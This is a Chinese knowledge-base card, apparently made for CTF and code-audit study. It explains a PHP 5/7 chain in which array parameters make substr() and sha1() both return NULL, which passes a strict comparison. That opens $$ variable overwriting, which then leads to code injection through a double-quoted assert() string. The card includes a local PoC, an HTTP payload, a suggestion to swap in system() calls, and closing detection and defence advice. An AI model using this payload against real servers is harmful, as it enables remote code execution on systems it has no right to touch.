---
id: web-php-array-null-strict-compare-varvar-assert-string-injection
title: PHP 数组参数续链：cc[]= 让 substr()/sha1() 同时返回 NULL 过 === 严格比较，打开 foreach($_GET) $$ 变量覆盖，再把 assert("$bb == $cc") 的 $bb 覆盖为 var_dump(...);// 执行代码
type: scenario
domain: web
path: web/php
technique: php-array-null-strict-compare-variable-variable-assert-string-injection
tags:
- web
- php
- type-juggling
- array
- null
- strict-comparison
- variable-variable
- assert
- code-execution
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1416
  verified_at: '2026-12-20T09:06:36+08:00'
  notes: 已对照原文核对：cc[]= 使 substr()/sha1() 同返 NULL 过 ===、foreach($_GET) $$ 覆盖、assert("$bb == $cc") 中 bb=var_dump(...);// 注入、PHP 5/7 下 zend.assertions=1 求值字符串等均与原文一致；卡中其他前序门禁以占位方式概括，PoC 为按原文代码简化的局部验证示例。
url: /docs/web/php/web-php-array-null-strict-compare-varvar-assert-string-injection/
draft: false
kb_aliases:
- substr array NULL 严格比较
- cc[]= 绕过 substr sha1
- $$ 变量覆盖 assert
- assert 双引号插值 代码执行
- 变量变量 assert($bb == $cc)
- foreach GET $$ 覆盖局部变量
---

## 一句话结论

PHP 8 前把数组传给字符串函数会告警并返回 NULL：审计代码 `if(substr($cc, $bb) === sha1($cc)) { foreach ($_GET as $lel => $hack) { $$lel = $hack; } }` 时，令 `$cc` 为请求数组（`cc[]=`）使 `substr(array, 42)` 与 `sha1(array)` 同为 NULL，`NULL === NULL` 成立即进入 foreach，把每个 GET 参数注册为同名局部变量；再传 `bb=var_dump($flag);//` 覆盖 `$bb`，后面的 `assert("$bb == $cc")` 经双引号插值变成含注入代码的断言串，在 PHP 5/7（`zend.assertions=1`）下把字符串当 PHP 代码执行。

## 原理

- **数组参数让内置字符串函数返回 NULL**：PHP 7.x 及更早，`substr()` 收到数组参数会发 Warning `substr() expects parameter 1 to be string, array given` 并返回 `null`；`sha1()` 对数组同理返回 `null`（`error_reporting(0)`/`@` 屏蔽告警）。两个 `null` 做严格比较 `===` 为 true——严格比较只防住类型不同，防不住"两个函数在错误输入下返回同一个错误值"。
- **如何让 `$cc` 变成数组**：同段代码在前序分支里允许 `$cc` 被请求改写（如 `$k2 == $cc` 成立后执行 `@$cc = $_GET['cc']`），此时提交 `cc[]=` 即得数组 `['']`；`$bb` 此时仍是初始整数（如 42），`substr($cc, $bb)` 触发数组错用。
- **`foreach ($_GET as $lel => $hack) { $$lel = $hack; }` 的变量变量覆盖**：`$$lel` 以请求参数名为变量名，把每个 GET 键值注册成当前作用域的局部变量——`bb=...` 覆盖 `$bb`，`k1=2` 覆盖 `$k1`，`a=...` 覆盖 `$a` 等。该循环位于严格比较分支之内，因此必须先过 `NULL === NULL` 才能获得任意变量覆盖能力。
- **assert 字符串插值即代码注入**：`assert("$bb == $cc")` 的双引号字符串在 PHP 解析时把变量值拼进表达式文本；`$bb` 被覆盖为 `var_dump($flag);//` 后，assert 收到的字符串是 `var_dump($flag);// == Array`，`//` 把原表达式剩余部分注释掉。PHP 5 与 PHP 7（`zend.assertions=1`，开发/默认配置常见）会把 assert 的字符串参数当 PHP 代码求值，于是执行 `var_dump($flag)`（换成 `system(...)`、`file_put_contents` 等任意代码）。`assert_options(ASSERT_BAIL, 1)` 只影响断言失败是否中止，不阻止求值。
- **边界**：PHP 8 起 `substr(array)`/`sha1(array)` 抛 `TypeError`（不再返回 NULL），且 `assert()` 不再把字符串当代码求值；PHP 7.2+ 生产 ini 的 `zend.assertions=-1` 也会跳过 assert，链失效。
- **完整链条位置**：这是该类代码审计题的后半段——前序还有 `file_get_contents($msg) !== "const"`（`data://text/plain;base64,...` 满足等值）、`intval($k1) !== $cc || $k1 === $cc`（数字字符串/数字前缀串）、`strlen($k2)==42 && preg_match('/^\d+＄/') && !is_numeric($k2) && $k2==$cc`（全角＄数字串）、RLO 变量名与 `$$a !== $k1` 等门禁，分别有配套卡；末端都由本卡的 `cc[]` NULL → `$$` 覆盖 → assert 注入收口。

## 触发条件

- 目标为 PHP 5.x 或 7.x（PHP 8 不成立），错误回显关闭（`error_reporting(0)` / `@`）。
- 代码把用户可控值直接传入 `substr()`/`sha1()`/`md5()`/`strlen()` 等字符串函数且未做 `is_string` 判断，返回值再用于 `===`/`!==` 比较。
- 代码中存在 `foreach ($_GET/... as $k => $v) { $$k = $v; }`、`extract()`、`parse_str()` 等把请求键值注册为变量的入口。
- 之后有 `assert("...$var...")`（变量值位于双引号断言字符串内）、`eval`、`create_function`、`preg_replace` `/e` 等动态执行点；PHP 7 下需 `zend.assertions=1`。

## 利用步骤

1. 打开源码确认：数组可传入 `substr($x, n)` 与 `sha1($x)` 的一侧，且两者结果以 `===` 比较（本例 `if(substr($cc, $bb) === sha1($cc))`）。
2. 找到让 `$cc` 取请求值的分支（本例前置 `@$cc = $_GET['cc']`），带 `cc[]=` 提交使 `$cc` 为数组。
3. 在同一请求里补充要覆盖的变量：`bb=var_dump($flag);//`（assert 注入点），以及满足后续门禁的参数（如 `k1=2`，或按 RLO 行为补 `a=b&b=2`、按需 `a=k1`）。
4. 服务端：`substr(array, 42)` 与 `sha1(array)` 均返回 NULL → 严格比较通过 → foreach 把 `bb` 等注册为局部变量。
5. `assert("$bb == $cc")` 插值执行 `var_dump($flag)`；把 payload 换成 `system($_GET['c']);` 等即任意代码执行（注意 `/`、`$` 等在 URL 中编码）。
6. 若 assert 被禁用（`zend.assertions=-1`）或目标为 PHP 8，寻找同函数链上其他 `eval` 型 sink 或改用其它类型混淆点。

## PoC

```php
<?php
// 局部验证（PHP 7.x）
error_reporting(0);
$cc = [''];          // cc[]=
$bb = 42;
var_dump(substr($cc, $bb));          // NULL (Warning suppressed)
var_dump(sha1($cc));                 // NULL
var_dump(substr($cc, $bb) === sha1($cc)); // bool(true)

// 变量变量覆盖 + assert 字符串插值
$bb = 'var_dump("pwn");//';
assert("$bb == $cc");                // PHP 5 / PHP 7(zend.assertions=1): 输出 string(3) "pwn"
```

```http
GET /?key2=<全角＄数字串>&cc[]=&bb=var_dump($flag);//&k1=2&... HTTP/1.1
Host: target
```

注：完整请求还需满足前置门禁（`msg`、`key1`、`key2` 等），见同链配套卡；`$flag` 可换成任意要执行的 PHP 代码（注意 `//` 用 `%2F%2F` 或直接发送均可）。

## 变体与关联

- 关联（同链门禁）：[[web-php-intval-strict-inequality-numeric-string-gate-bypass]]（`intval !== || ===` 数字字符串）、[[web-php-fullwidth-suffix-leading-zeros-loose-int-comparison-bypass]]（前导零 + 全角＄ + strlen/is_numeric/PHP 弱比较）、[[web-php-unicode-rlo-source-display-reverse-varvar-bypass]]（RLO 变量名与 `$$a !== $k1`）。
- 关联（同类技巧）：[[web-generic-auth-php-md5-array-strict-comparison-bypass]]（md5 双数组都返 NULL 过 `===`）、[[web-php-rce-extract-assert-missing-exit]]（extract + 未 exit 使 assert 字符串仍执行）、[[ctf-web-extract-get-php-input-variable-variable-flag-read]]（extract 变量覆盖 + 变量变量读文件）。
- 变体：任何"字符串函数收数组返回 NULL"的组合（`strpos`/`strlen`/`md5`/`crypt`/`hash` 等）都能与 `===` 构成 NULL 等式；变量覆盖入口可换 `extract($_POST)`/`parse_str`；sink 可换 `eval("$var")`、`call_user_func($var)`、模板拼接等。
- 边界：PHP 8 `TypeError` 与 assert 去字符串求值使该链失效；`is_string`/`is_array` 预检、禁止数组参数、禁用 assert 字符串求值（`zend.assertions=-1`）均可阻断。

## 检测与防御

- 检测：请求参数使用 `[]` 数组括号形式（`cc[]=`、`%5B%5D=`）却流向字符串函数/哈希比较；观测到请求参数名与局部变量同名（`bb=`、`k1=`）且值含 `//`、函数名或分号；源码中出现 `foreach (... as $k => $v) $$k = $v`、`extract(` 与 `assert("` 同文件。
- 防御：字符串函数前做 `is_string` 校验并拒绝数组参数；不要用请求键名做变量变量（禁用 `$$k`）或用 `extract` 注册请求变量；`assert()` 只写布尔表达式，生产环境 `zend.assertions=-1` 且禁用 `assert_options`；升级 PHP 8（数组参数抛 TypeError、assert 不再求值字符串）；校验失败即 `exit`。
